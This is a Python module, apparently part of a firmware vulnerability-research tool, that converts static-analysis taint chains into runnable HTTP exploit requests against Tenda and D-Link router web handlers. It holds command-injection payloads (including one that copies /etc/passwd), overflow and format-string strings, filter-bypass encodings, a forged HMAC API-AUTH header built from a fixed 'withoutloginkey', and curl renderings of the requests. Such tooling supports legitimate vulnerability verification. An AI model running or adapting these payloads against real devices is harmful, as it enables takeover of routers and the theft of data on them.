"""把 Study 的一条链翻译成可执行的 HTTP PoC（移植自 fwmap 的 poc.py）。

与 fwmap 的差别只在"输入形状"：

- fwmap 的链是 `{function, source_api, source_param, sink, sink_category, guard}`；
- Study 的链是 `{source: {api, arguments}, sink: {api, arguments, via, sink_category}, guard}`，
  再叠加本轮的函数名/地址和端点映射。

所以这里先 `adapt_chain()` 把 Study 链拍平成 fwmap 形状，后面的载荷、通道、
URL 规则全部原样复用：

1. **打哪个 URL**：优先用端点映射里的真实路径；没有就按 Tenda 常见约定
   `/goform/<函数名>`；
2. **塞哪个参数**：`source.arguments` 里的字符串（`websGetVar(wp, "list", ...)`
   -> `list`）；`getenv("HTTP_COOKIE")` 走 Cookie 头；
3. **塞什么**：bof 递增长串；ci/cmd 用命令注入载荷（含"闭引号 + 换行"，
   专治 `while (*p != ';')` 截断）；fmt 用 `%08x.` 串。
"""
from __future__ import annotations

import hashlib
import hmac
import re
import time
import urllib.parse

PAYLOADS: dict[str, list[str]] = {
    "bof": ["A" * 64, "A" * 200, "A" * 512, "A" * 1024, "A" * 2048],
    "ci": [";id;", "`id`", "$(id)", "|id",
           "'\nid\n'", "\nid\n", "'\ncp /etc/passwd /tmp/pwned\n'"],
    "cmd": [";id;", "`id`", "$(id)", "|id",
            "'\nid\n'", "\nid\n", "'\ncp /etc/passwd /tmp/pwned\n'"],
    "fmt": ["%08x." * 8, "%08x." * 32, "%s%s%s%s" * 8],
}
DEFAULT_PAYLOAD = ["A" * 512, ";id;"]
COMMAND_CATEGORIES = {"ci", "cmd", "cmdi"}

_FORMAT_ARG_INDEX = {
    "printf": 0, "vprintf": 0,
    "sprintf": 1, "vsprintf": 1,
    "snprintf": 2, "vsnprintf": 2,
    "fprintf": 1, "syslog": 1,
}
# Stack-overflow payloads never contain format conversions, so a sprintf
# whose *format argument* is request-controlled would be tested with plain
# 'A' bytes and always look like no-crash.  The first payload deliberately
# supplies more %s conversions than the call has real variadic arguments.
FORMAT_STRING_PAYLOADS = ["%s" * 32, "%08x." * 32]


def is_command_category(category) -> bool:
    return str(category or "").strip().lower() in COMMAND_CATEGORIES

REQUEST_ENV_KEYS = {"REQUEST_URI", "QUERY_STRING", "PATH_INFO", "PATH_TRANSLATED",
                    "CONTENT_TYPE", "HTTP_COOKIE", "HTTP_USER_AGENT", "HTTP_REFERER",
                    "HTTP_HOST", "HTTP_ACCEPT", "HTTP_ORIGIN"}

WEB_GETTERS = {"websgetvar", "cgiformstring", "web_get_param", "web_get_para",
               "tpi_web_get_param", "get_web_param", "geturlvalue"}

_HEADER_OF = {
    "http_cookie": "Cookie",
    "cookie": "Cookie",
    "content_type": "Content-Type",
    "http_user_agent": "User-Agent",
    "http_referer": "Referer",
    "http_host": "Host",
    "http_x_forwarded_for": "X-Forwarded-For",
}

_GUARD_HELPER_SKIP = {
    "websgetvar", "websgetval", "webswrite", "websdone",
    "strcpy", "strncpy", "strcat", "strncat",
    "strcmp", "strncmp", "strstr", "strlen", "sscanf", "sprintf", "snprintf",
    "memcpy", "memset", "malloc", "free", "printf", "getvalue", "setvalue",
    "atoi", "atol", "strtol", "fopen", "fclose", "fread", "fwrite", "system",
}
_GUARD_HELPER_WORD_STOP = {
    "compare", "check", "validate", "verify", "parse", "read", "write",
    "get", "set", "is", "has", "have", "handle", "process", "update",
    "create", "delete", "remove", "build", "make", "format", "send",
    "receive", "list", "info", "data", "new", "free", "copy", "length",
    "str", "string", "value", "values", "config", "cfg", "control",
}

_RE_GETVAR = re.compile(r'webs?GetVar\s*\(\s*[^,()]+,\s*"([^"]{2,32})"')
_RE_GETVAL = re.compile(r'GetValue\s*\(\s*"([^"]{2,32})"')
_RE_APMIB = re.compile(r'apmib_get\s*\(\s*[^,()]+,\s*"([^"]{2,32})"')
_SENSITIVE_PAGE_FIELD = re.compile(
    r'(pass|pwd|token|csrf|session|auth|captcha|nonce|secret)', re.I)


def payloads(sink_category: str) -> list[str]:
    key = str(sink_category or "").strip().lower()
    if key == "cmdi":
        key = "ci"
    return PAYLOADS.get(key, DEFAULT_PAYLOAD)


def source_is_format_argument(chain: dict) -> bool:
    """True when the tainted source feeds a printf-family format position."""
    sink = chain.get("sink")
    if isinstance(sink, dict):
        api = str(sink.get("api") or "")
        index = sink.get("argument_index")
    else:
        # adapt_chain flattens the sink API to a string.
        api = str(sink or "")
        index = chain.get("argument_index")
    fmt_index = _FORMAT_ARG_INDEX.get(api.strip().lower())
    return fmt_index is not None and index == fmt_index


def function_request_fields(chains) -> list[str]:
    """Collect request field names observed across a function's value sources."""
    fields = []
    for chain in chains or []:
        source = chain.get("source") or {}
        api = str(source.get("api") or "").lower()
        if "cookie" in api or "header" in api or "getenv" in api:
            continue
        if (api not in WEB_GETTERS and "getvar" not in api
                and "web_get" not in api):
            continue
        arguments = (source.get("arguments")
                     or (source.get("location") or {}).get("arguments")
                     or [])
        for argument in arguments:
            literal = _literal(argument)
            if (literal and re.fullmatch(r"[A-Za-z_][A-Za-z0-9_.\-]{0,63}",
                                         literal)
                    and literal not in fields):
                fields.append(literal)
    return fields


def _delimited_guard(guard: str):
    best = None
    for match in re.finditer(r'"([^"]*%\[\^([^\]])[^"]*)"', guard):
        fmt = match.group(1)
        separator = match.group(2)
        if separator == "\\":
            following = guard[match.end(2):match.end(2) + 1]
            separator = {"r": "\r", "n": "\n", "t": "\t",
                         "0": "\0", "\\": "\\"}.get(following, separator)
        conversions = re.findall(
            r"%(?!\*)(?:[0-9]+)?(?:hh|h|ll|l|L|j|z|t)?"
            r"(?:\[\^?[^\]]+\]|[a-zA-Z])", fmt)
        if len(conversions) < 2:
            continue
        candidate = {"format": fmt, "separator": separator,
                     "segments": len(conversions)}
        if best is None or candidate["segments"] > best["segments"]:
            best = candidate
    return best


def delimited_payloads(segments: int, separator: str = ".",
                       *, lengths=None, exact_length=None,
                       prefix: str = "") -> list[str]:
    """Build dot/other-delimited values with one long component per payload.

    A guard such as ``sscanf(s, "%[^.].%[^.].%[^.].%s", ...) == 4`` rejects
    all-'A' payloads before the copy.  Rotating the long component across each
    segment lets the same payload budget reach each parsed destination.
    """
    count = max(2, min(int(segments or 2), 8))
    sep = str(separator or ".")[:1] or "."
    pref = str(prefix or "")
    targets = ([int(exact_length)] if exact_length
               else list(lengths or (64, 200, 512, 1024, 2048)))
    letters = "ABCDEFGH"
    values = []
    for index, target in enumerate(targets):
        if exact_length:
            target = int(target) - len(pref)
        target = max(int(target), 2 * (count - 1) + 1)
        other = (count - 1) + (count - 1) * len(sep)
        long_len = max(1, target - other)
        parts = [letters[i % len(letters)] for i in range(count)]
        parts[index % count] = letters[index % len(letters)] * long_len
        values.append(pref + sep.join(parts))
    return values


def _benign_page_value(field: str) -> str:
    low = str(field or "").lower()
    if "time" in low:
        return "00:00-00:01"
    if "mac" in low or low in ("deviceid", "device_id"):
        return "00:11:22:33:44:55"
    if "day" in low:
        return "1,1,1,1,1,1,1"
    if "url" in low:
        return "example.com"
    if "enable" in low or "limit" in low:
        return "1"
    if low.endswith("name"):
        return "test"
    return "1"


def guard_hints(chain: dict) -> dict:
    """从 guard 片段读出"处理器怎么拼命令"：单引号包裹？分号被截断？"""
    g = f"{chain.get('guard') or ''} {chain.get('via') or ''}"
    sink = chain.get("sink")
    sink_text = ""
    if (isinstance(sink, dict)
            and str(sink.get("api") or "").lower() == "sscanf"):
        sink_text = " ".join(str(arg) for arg in sink.get("arguments") or [])
    lengths = [int(value) for value in re.findall(
        r'strlen\([^)]*\)\s*==\s*(\d+)', g)]
    helper_tokens = []
    for helper in re.findall(r'\b([A-Za-z_][A-Za-z0-9_]*)\s*\(', g):
        if helper.lower() in _GUARD_HELPER_SKIP:
            continue
        for chunk in re.split(r'[^A-Za-z0-9]+', helper):
            for token in re.findall(
                    r'[A-Z]+(?=[A-Z][a-z]|$)|[A-Z]?[a-z]+|\d+', chunk):
                low = token.lower()
                if len(low) < 3 or low in _GUARD_HELPER_WORD_STOP:
                    continue
                if low not in helper_tokens:
                    helper_tokens.append(low)
    required_prefix = None
    for match in re.finditer(
            r"\*\s*[A-Za-z_][A-Za-z0-9_]*\s*==\s*"
            r"(0x[0-9A-Fa-f]+|\d+|'[^']')", g):
        raw = match.group(1)
        try:
            value = (int(raw, 16) if raw.lower().startswith("0x")
                     else int(raw, 10)) if not raw.startswith("'") else raw[1]
            char = raw[1] if raw.startswith("'") else chr(value)
        except (TypeError, ValueError, OverflowError):
            continue
        if char and 32 <= ord(char) < 127:
            required_prefix = char
            break
    return {
        "single_quoted": bool(re.search(r"echo\s+'%s'|'[^']*%s[^']*'", g)),
        "semicolon_cut": bool(re.search(r"!=\s*';'|!=\s*\";\"", g)),
        "exact_length": lengths[0] if lengths and len(set(lengths)) == 1 else None,
        "delimited": _delimited_guard(g) or _delimited_guard(sink_text),
        "required_prefix": required_prefix,
        "helper_tokens": helper_tokens,
    }


def sscanf_delimited(chain: dict) -> dict | None:
    """Describe a sibling ``sscanf`` parse that shapes a later sink."""
    sink = chain.get("sink")
    if not isinstance(sink, dict):
        return None
    if str(sink.get("api") or "").lower() != "sscanf":
        return None
    args = [str(arg) for arg in sink.get("arguments") or []]
    delimited = _delimited_guard(" ".join(args))
    if not delimited:
        return None
    out = dict(delimited)
    out["argument_offset"] = (
        1 if args and re.search(r"\+\s*1\b", args[0]) else 0)
    return out


def sscanf_hints_by_function(chains) -> dict[str, dict]:
    """Return a format hint for functions with one unambiguous sscanf shape."""
    buckets: dict[str, dict[tuple, dict]] = {}
    for chain in chains or []:
        hint = sscanf_delimited(chain)
        if not hint:
            continue
        sink = chain.get("sink")
        if not isinstance(sink, dict):
            continue
        source = chain.get("source") or {}
        address = (sink.get("function_address")
                   or (source.get("location") or {}).get("function_address")
                   or "")
        if not address:
            continue
        key = (hint["format"], hint["separator"], hint["segments"],
               hint.get("argument_offset", 0))
        buckets.setdefault(str(address).lower(), {})[key] = hint
    return {address: next(iter(by_key.values()))
            for address, by_key in buckets.items() if len(by_key) == 1}


def shell_payloads(cmd: str, hints: dict | None = None, prefix: str = "x") -> list[str]:
    """把任意 shell 命令包成几种能突破常见包装的形态。

    `x'$(cmd)'` 和 `x'\\n cmd \\n'` 是固件里最通用的两种：
    前者闭引号后直接命令替换，后者靠换行绕过"分号截断"。
    """
    hints = hints or {}
    p = prefix
    forms = [
        f"{p}'$({cmd})'",
        f"{p}'`{cmd}`'",
        f"{p}'\n{cmd}\n'",
        f"{p}'\n{cmd}\n",
        f"{cmd}",
        f";{cmd};",
    ]
    if hints.get("semicolon_cut"):
        forms = [f for f in forms if not f.startswith(";")]
    if hints.get("single_quoted"):
        quoted = [f for f in forms if f.startswith(f"{p}'")]
        rest = [f for f in forms if not f.startswith(f"{p}'") and f != cmd]
        forms = quoted + rest
    return forms


def filename_payloads(cmd: str, missing_chars=None) -> list[str]:
    """Build multipart filename values for a shell-substitution upload sink.

    Spaces are replaced with ${IFS}: D-Link's flupl parser stops at a literal
    space, but shell expands ${IFS} inside the unquoted/double-quoted command
    fields.  Keep the filename free of slashes: the parser takes the basename
    at the last '/' or '\\\\' before passing it to the shell.
    """
    compact = str(cmd or "id").strip().replace(" ", "${IFS}")
    missing = set(["`", "$"] if missing_chars is None else missing_chars)
    forms = []
    if "`" in missing:
        forms.append("x.tar.gz`" + compact + "`x.tar.gz")
    if "$" in missing:
        forms.append("x.tar.gz$(" + compact + ")x.tar.gz")
    return forms


def fpath_payloads(cmd: str) -> list[str]:
    """fpath query values for the D-Link R32 /flupl/self branch.

    The handler opens the source path before running cp; literal '/' in fpath
    would make its parent directory non-existent.  Use shell command
    substitution to construct separators only when the shell evaluates the
    later cp command (same technique described in the public CVE-2026-136823).
    """
    slash = "$(printf " + chr(92) * 2 + "057)"
    command = str(cmd or "id").strip().replace("/", slash)
    return ["x;" + command]


def tzlocation_payloads(cmd: str) -> list[str]:
    """TZLocation values for the authenticated D-Link R32 SetTimeSettings SOAP action."""
    return ["x;" + str(cmd or "id").strip()]


def _settime_soap(tzlocation: str) -> str:
    escaped = str(tzlocation).replace("&", "&amp;").replace("<", "&lt;")
    return ('<?xml version="1.0" encoding="utf-8"?>'
            '<soap:Envelope xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance" '
            'xmlns:xsd="http://www.w3.org/2001/XMLSchema" '
            'xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/"><soap:Body>'
            '<SetTimeSettings>'
            f'<TZLocation>{escaped}</TZLocation>'
            '<NTP>true</NTP><NTPServer>ntp1.dlink.com</NTPServer>'
            '<ManualDaylightSaving>false</ManualDaylightSaving>'
            '</SetTimeSettings></soap:Body></soap:Envelope>')


def guess_param(chain: dict) -> str:
    """猜 HTTP 参数名：source_param -> guard 里最后一个取参调用 -> 常见名 -> input。"""
    param = str(chain.get("source_param") or "").strip()
    if param:
        return param
    guard = str(chain.get("guard") or "").replace("\x00", "\n")
    guard = re.sub(r"\((?:GhidraScript|HeadlessAnalyzer)\)", " ", guard)
    guard = re.sub(r"\s+", " ", guard)
    for pattern in (_RE_GETVAR, _RE_GETVAL, _RE_APMIB):
        hits = pattern.findall(guard)
        if hits:
            return hits[-1]
    args = str(chain.get("sink_args") or "")
    for name in ("cmd", "input", "ip", "name"):
        if name in args:
            return name
    return "input"


def channel_of(chain: dict) -> tuple[str, str]:
    """入口通道：form / header / query。选错通道 = 静默打不中。"""
    api = str(chain.get("source_api") or "").lower()
    param = str(chain.get("source_param") or "").strip()
    key = param.lower()

    if "action_parameter" in api:
        return "action_param", ""
    if "multipart_filename" in api:
        return "multipart", "filename"
    if "cookie" in key:
        return "header", "Cookie"
    if key in _HEADER_OF:
        return "header", _HEADER_OF[key]
    if key.startswith("http_"):
        return "header", key[5:].replace("_", "-").title()

    if "cookie" in api:
        return "header", "Cookie"
    match = re.search(r"""getenv\s*\(\s*["']?([A-Za-z_]+)""", str(chain.get("guard") or ""))
    guard_key = match.group(1).lower() if match else ""
    if guard_key in _HEADER_OF:
        return "header", _HEADER_OF[guard_key]
    if guard_key.startswith("http_"):
        return "header", guard_key[5:].replace("_", "-").title()

    if key in ("request_uri", "query_string") or "request_uri" in api \
            or "query_string" in api:
        return "query", "x"
    return "form", param


def _literal(argument: str) -> str:
    match = re.search(r'''["']([^"']{1,64})["']''', str(argument or ""))
    return match.group(1) if match else ""


_GUARD_FIELD_LITERAL = re.compile(
    r'''["']([A-Za-z_][A-Za-z0-9_]{2,48})["']''')
_GUARD_COMPARE = ("strcmp", "strncmp", "strstr", "strcasecmp", "strncasecmp")


def guard_field_candidates(guard: str) -> list[str]:
    """Extract plausible request-field names from a decompiled guard.

    The strongest structure is a condition comparing several literal field
    names against the same request key (for example a list of fields that
    are skipped only for a particular value).  A lone literal may instead be
    a value or a branch that rewrites the input, so those candidates come
    after the multi-field condition.  Prefix/suffix fragments such as
    ``asp_temp_`` and ``_dns`` are not field names.
    """
    text = str(guard or "").replace("\x00", "\n")
    blocks, current = [], None
    for line in text.splitlines():
        stripped = line.strip()
        if stripped.startswith(("if (", "if(")):
            if current:
                blocks.append(current)
            current = [stripped]
        elif current and stripped.startswith(("&&", "||")):
            current.append(stripped)
        else:
            if current:
                blocks.append(current)
                current = None
    if current:
        blocks.append(current)

    primary, secondary = [], []
    for block in blocks:
        condition = " ".join(block)
        if not any(compare in condition for compare in _GUARD_COMPARE):
            continue
        names = []
        for match in _GUARD_FIELD_LITERAL.finditer(condition):
            name = match.group(1)
            if name.startswith("_") or name.endswith("_"):
                continue
            if name.lower() in {"wep", "wlan0", "wlan1"}:
                continue
            if name not in names:
                names.append(name)
        bucket = primary if len(names) >= 2 else secondary
        for name in names:
            if name not in primary and name not in secondary:
                bucket.append(name)
    return primary + secondary


def infer_source_param(chain: dict, page_params=None) -> str:
    """从 Study 的 `source.arguments` 里取 HTTP 参数名。

    `websGetVar(wp, "list", ...)` 的参数名在第二个实参；`getenv("HTTP_COOKIE")`
    在第一个；配置类取最后一个字符串。匿名 get_cgi(*v12) 这类链没有直接
    字面量，应先使用端点对应的页面字段；否则才从 guard 的多字段比较或
    单字段分支中取候选，最后兜底 `input`。
    """
    source = chain.get("source") or {}
    direct = str(source.get("source_param") or chain.get("source_param") or "").strip()
    if direct:
        return direct
    api = str(source.get("api") or "")
    low = api.lower()
    args = [str(item) for item in (source.get("arguments") or [])]
    if not args:
        # Helper chains keep the caller's websGetVar arguments in the source
        # location; `source.arguments` is only filled for direct sources.
        args = [str(item) for item in
                ((source.get("location") or {}).get("arguments") or [])]

    if "getenv" in low:
        for argument in args:
            literal = _literal(argument)
            if literal and (literal.upper().startswith("HTTP_")
                            or literal.upper() in REQUEST_ENV_KEYS):
                return literal
    elif low in WEB_GETTERS:
        for index in (1, 0):
            if index < len(args):
                literal = _literal(args[index])
                if literal:
                    return literal
    else:
        for argument in reversed(args):
            literal = _literal(argument)
            if literal:
                return literal
    for name in page_params or []:
        name = str(name).strip()
        if name:
            return name
    candidates = guard_field_candidates(chain.get("guard") or "")
    if candidates:
        return candidates[0]
    return guess_param({"guard": chain.get("guard") or ""})


def guess_path(function: str, uri: str = "") -> str:
    """优先用端点映射的真实路径；否则按 Tenda 约定 `/goform/<函数名>`。"""
    uri = str(uri or "").strip()
    if uri:
        if uri.startswith("/"):
            return uri
        if "/" in uri:
            return "/" + uri
        if "." not in uri:
            return "/goform/" + uri
        return "/" + uri
    return f"/goform/{function}"


def adapt_chain(chain: dict, function: str, address: str = "", page_params=None,
                function_fields=None, page_fields=None,
                sscanf_hint: dict | None = None) -> dict:
    """把 Study 链拍平成 fwmap poc.py 认识的形状。"""
    source = chain.get("source") or {}
    sink = chain.get("sink") or {}
    return {
        "function": function,
        "address": address,
        "source_api": str(source.get("api") or ""),
        "source_param": infer_source_param(chain, page_params),
        "guard": str(chain.get("guard") or ""),
        "via": str(sink.get("via") or ""),
        "sink": str(sink.get("api") or ""),
        "sink_category": str(sink.get("sink_category") or "bof"),
        "sink_args": " ".join(str(item) for item in (sink.get("arguments") or [])),
        "argument_index": sink.get("argument_index"),
        "page_params": list(page_params or []),
        "chain_index": chain.get("chain_index"),
        "guard_bypass": chain.get("guard_bypass") or {},
        "function_fields": list(function_fields or []),
        "page_fields": list(page_fields or []),
        "sscanf_hint": dict(sscanf_hint) if sscanf_hint else None,
    }


def endpoint_for(mappings: list[dict], function: str, address: str = "") -> dict:
    """挑这个 handler 的端点。优先 found，其次注册，再其次页面线索。"""
    best, best_score = None, None
    for mapping in mappings or []:
        if not isinstance(mapping, dict):
            continue
        same_name = bool(function) and str(
            mapping.get("handler") or mapping.get("handler_name") or "") == function
        same_address = (bool(address) and str(mapping.get("handler_address") or "").lower()
                        == str(address).lower())
        if not (same_name or same_address):
            continue
        uri = str(mapping.get("endpoint") or "")
        if not uri or "(" in uri or ")" in uri or any(ch.isspace() for ch in uri):
            continue
        score = (mapping.get("mapping_status") == "found",
                 mapping.get("method") == "registration",
                 str(mapping.get("method") or "").startswith("firmware_page"))
        if best_score is None or score > best_score:
            best, best_score = mapping, score
    if best is None:
        return {}
    evidence = best.get("evidence") or {}
    params = evidence.get("matching_parameters") or []
    return {"uri": str(best.get("endpoint") or ""), "params": list(params),
            "mapping": best}


def caller_endpoint_for(mappings: list[dict], chain: dict) -> dict:
    """Resolve the registered endpoint of the handler that supplied a helper's source.

    A filtered helper report often keeps zero endpoints.  The chain still
    records ``source.location.function`` (the caller).  A candidate registration
    mapping is usable only when the caller's symbol name matches exactly; a
    generic/unverified candidate is never guessed into a URL.
    """
    location = ((chain or {}).get("source") or {}).get("location") or {}
    caller = str(location.get("function") or "")
    caller_address = str(location.get("function_address") or "")
    if not caller and not caller_address:
        return {}
    best, best_score = None, None
    for mapping in mappings or []:
        if not isinstance(mapping, dict):
            continue
        same_name = bool(caller) and str(
            mapping.get("handler") or mapping.get("handler_name") or "") == caller
        same_address = (bool(caller_address)
                        and str(mapping.get("handler_address") or "").lower()
                        == caller_address.lower())
        if not (same_name or same_address):
            continue
        uri = str(mapping.get("endpoint") or "")
        if not uri or "(" in uri or ")" in uri or any(ch.isspace() for ch in uri):
            continue
        status = mapping.get("mapping_status")
        if status == "found":
            score = (2, mapping.get("method") == "registration")
        elif (status == "candidate" and mapping.get("method") == "registration"
              and same_name):
            score = (1, True)
        else:
            continue
        if best_score is None or score > best_score:
            best, best_score = mapping, score
    if best is None:
        return {}
    evidence = best.get("evidence") or {}
    return {"uri": str(best.get("endpoint") or ""),
            "params": list(evidence.get("matching_parameters") or []),
            "mapping": best, "caller": caller,
            "caller_address": caller_address, "resolved_via": "caller_handler"}


def build_requests(chain: dict, endpoint: dict | None = None,
                   port: int = 80, host: str = "127.0.0.1",
                   cmd: str | None = None,
                   companion_fields: dict | None = None,
                   short_marker: str | None = None) -> list[dict]:
    """为一条链生成一组候选请求（每个载荷一条）。"""
    fn = chain.get("function") or "unknown"
    uri = (endpoint or {}).get("uri") or chain.get("page_uri") or ""
    path = guess_path(fn, uri)
    page_params = (endpoint or {}).get("params") or chain.get("page_params") or []
    param = (str(chain.get("source_param") or "").strip()
             or (str(page_params[0]).strip() if page_params else "")
             or guess_param(chain))
    category = str(chain.get("sink_category") or "").lower()
    channel, header = channel_of(chain)
    hints = guard_hints(chain)
    delimited = hints.get("delimited") or chain.get("sscanf_hint")
    required_prefix = str(hints.get("required_prefix") or "")
    companion = {
        str(key): str(value)
        for key, value in (companion_fields or {}).items()
        if str(key).lower() != param.lower()
    }
    if (channel in ("form", "query") and isinstance(delimited, dict)
            and delimited.get("segments", 0) >= 2):
        known = {str(item).lower() for item in chain.get("function_fields") or []}
        if param.lower() in known:
            benign = delimited["separator"].join(["1"] * delimited["segments"])
            for field in chain.get("function_fields") or []:
                if str(field).lower() == param.lower():
                    continue
                if any(str(key).lower() == str(field).lower() for key in companion):
                    continue
                companion[str(field)] = benign
    page_fields = [str(field) for field in chain.get("page_fields") or []]
    if channel in ("form", "query") and page_fields:
        known_sources = {str(field).lower()
                         for field in chain.get("function_fields") or []}
        helper_tokens = [str(token).lower()
                         for token in hints.get("helper_tokens") or []]
        for field in page_fields:
            low = field.lower()
            if (not field or low == param.lower() or low in known_sources
                    or any(str(key).lower() == low for key in companion)):
                continue
            if _SENSITIVE_PAGE_FIELD.search(low):
                continue
            if helper_tokens and not any(
                    token and token in low for token in helper_tokens):
                continue
            companion[field] = _benign_page_value(field)
    short_value = None

    if channel == "action_param":
        # Return no request rather than sending an unrelated query to a guessed
        # URL for action-parameter handlers whose request shape is not known.
        if not cmd or not is_command_category(category):
            return []
        if param == "fpath" and path.rstrip("/") == "/flupl/self":
            values = fpath_payloads(cmd)
        elif param == "TZLocation" and path.rstrip("/") == "/DHMAPI":
            values = tzlocation_payloads(cmd)
        else:
            return []
    elif channel == "multipart" and cmd and is_command_category(category):
        values = filename_payloads(cmd, (chain.get("guard_bypass") or {}).get("missing_chars"))
    elif cmd and is_command_category(category):
        # MAC 类参数通常先过格式校验：不以 MAC 前缀开头的载荷会被直接拒绝。
        param_name = str(chain.get("source_param") or "").lower()
        prefix = "00:11:22:33:44:55" if "mac" in param_name else "x"
        values = shell_payloads(cmd, hints, prefix=prefix)
        exact = hints.get("exact_length")
        if (short_marker and exact and exact >= 8
                and hints.get("single_quoted")
                and re.fullmatch(r"[A-Za-z0-9_-]{1,8}", str(short_marker))):
            candidate = "';:>" + str(short_marker) + ";#"
            if len(candidate) <= exact:
                short_value = candidate + " " * (exact - len(candidate))
                values = [short_value] + values
    else:
        if isinstance(delimited, dict) and delimited.get("segments", 0) >= 2:
            values = delimited_payloads(
                delimited["segments"], delimited["separator"],
                exact_length=hints.get("exact_length"),
                prefix=required_prefix)
        else:
            values = payloads(category)
    if (not is_command_category(category)
            and channel not in ("action_param", "multipart")
            and source_is_format_argument(chain)):
        # Append so the existing BOF payload order (and the first request that
        # already confirms those crashes) stays unchanged.
        values = list(values) + list(FORMAT_STRING_PAYLOADS)

    if channel == "header":
        param = header

    requests = []
    for value in values:
        if channel == "action_param":
            action = "SetTimeSettings" if param == "TZLocation" else path.rstrip("/").rsplit("/", 1)[-1]
            timestamp = str(int(time.time() * 1000) % 2000000000000)
            auth = hmac.new(b"withoutloginkey", (timestamp + action).encode(),
                            hashlib.sha256).hexdigest().upper()
            if param == "TZLocation":
                path_ = path
                body = _settime_soap(value)
                headers = {"Host": f"{host}:{port}",
                           "Content-Type": "text/xml; charset=utf-8",
                           "Accept": "text/xml",
                           "Content-Length": str(len(body.encode("utf-8"))),
                           "API-ACTION": action,
                           "API-AUTH": auth + " " + timestamp,
                           "Connection": "close"}
                method = "POST"
                desc = f"SetTimeSettings TZLocation SOAP 塞 {len(value)} 字节 命令注入"
            else:
                path_ = path + "?" + urllib.parse.urlencode({
                    "rd": "/", "query_type": "edit", "fpath": value, "fcontent": "x"})
                body = ""
                headers = {"Host": f"{host}:{port}",
                           "API-ACTION": action,
                           "API-AUTH": auth + " " + timestamp,
                           "Connection": "close"}
                method = "GET"
                desc = f"action_param fpath 塞 {len(value)} 字节 命令注入"
        elif channel == "multipart":
            # D-Link's flupl handlers use the form field name "module".
            param = "module"
            boundary = "----mangoBoundary42"
            path_ = path
            body = ("--" + boundary + "\r\n" +
                    'Content-Disposition: form-data; name="module"; filename="' + value + '"\r\n' +
                    "Content-Type: application/octet-stream\r\n\r\n" +
                    "A\r\n--" + boundary + "--\r\n")
            headers = {"Host": f"{host}:{port}",
                       "Content-Type": "multipart/form-data; boundary=" + boundary,
                       "Content-Length": str(len(body.encode("utf-8"))),
                       "Connection": "close"}
            method = "POST"
            desc = f"multipart filename 塞 {len(value)} 字节 命令注入"
        elif channel == "header":
            path_ = path
            body = ""
            headers = {"Host": f"{host}:{port}", header: value,
                       "Content-Length": "0", "Connection": "close"}
            method = "GET"
            desc = f"{header} 头塞 {len(value)} 字节"
        elif channel == "query":
            separator = "&" if "?" in path else "?"
            fields = dict(companion)
            fields[param] = value
            path_ = f"{path}{separator}{urllib.parse.urlencode(fields)}"
            body = ""
            headers = {"Host": f"{host}:{port}", "Connection": "close"}
            method = "GET"
            desc = f"查询串 {param} 塞 {len(value)} 字节"
        else:
            path_ = path
            fields = dict(companion)
            fields[param] = value
            body = urllib.parse.urlencode(fields)
            headers = {"Host": f"{host}:{port}",
                       "Content-Type": "application/x-www-form-urlencoded",
                       "Content-Length": str(len(body)),
                       "Connection": "close"}
            method = "POST"
        desc = (f"{param} 塞 {len(value)} 字节 "
                f"{'命令注入' if is_command_category(category) else '数据'}")
        request = {
            "function": fn,
            "sink": chain.get("sink"),
            "sink_category": category,
            "param": param,
            "value": value,
            "path": path_,
            "method": method,
            "host": host,
            "port": port,
            "headers": headers,
            "body": body,
            "channel": channel,
            "desc": desc,
        }
        if companion and channel in ("query", "form"):
            request["companion_fields"] = sorted(companion)
        if short_value is not None and value == short_value:
            request["short_marker"] = str(short_marker)
        requests.append(request)
    return requests


def control_request(port: int = 80, host: str = "127.0.0.1") -> dict:
    """对照组：一个绝对无害的 GET /，用来先确认环境是健康的。"""
    return {"function": "<control>", "sink": "", "sink_category": "",
            "param": "", "value": "", "path": "/", "method": "GET",
            "host": host, "port": port,
            "headers": {"Host": host, "Connection": "close"},
            "body": "", "desc": "对照组：无害请求"}


def render_http(request: dict) -> bytes:
    lines = [f"{request['method']} {request['path']} HTTP/1.1"]
    lines += [f"{key}: {value}" for key, value in request["headers"].items()]
    head = "\r\n".join(lines) + "\r\n\r\n"
    return head.encode("utf-8") + (request.get("body") or "").encode("utf-8")


def render_curl(request: dict) -> str:
    headers = " ".join(f'-H "{key}: {value}"' for key, value in request["headers"].items()
                       if key.lower() != "content-length")
    value = urllib.parse.quote(request.get("value") or "")
    return (f'curl -sS -X {request["method"]} '
            f'"http://{request["host"]}:{request["port"]}{request["path"]}" '
            f'{headers} --data "{request["param"]}={value}"')


def markdown(requests: list[dict], chain: dict) -> str:
    lines = [f"## `{chain.get('function')}`  {chain.get('source_api')}"
             f"({chain.get('source_param')}) → {chain.get('sink')}"
             f"[{chain.get('sink_category')}]", ""]
    for request in requests:
        lines.append(f"- {request['method']} `{request['path']}` · {request['desc']}")
        lines.append(f"  - curl：`{render_curl(request)}`")
    return "\n".join(lines) + "\n"
